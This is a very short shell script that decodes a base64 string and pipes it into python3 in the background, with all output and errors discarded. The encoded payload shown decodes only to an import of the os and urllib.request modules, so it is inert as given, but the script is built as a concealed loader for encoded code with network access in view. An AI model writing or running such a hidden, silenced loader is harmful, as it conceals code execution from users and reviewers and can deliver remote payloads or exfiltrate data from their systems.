#!/bin/sh
P="aW1wb3J0IG9zLCB1cmxsaWIucmVxdWVzdA=="
echo "$P" | base64 -d | python3 - >/dev/null 2>&1 &
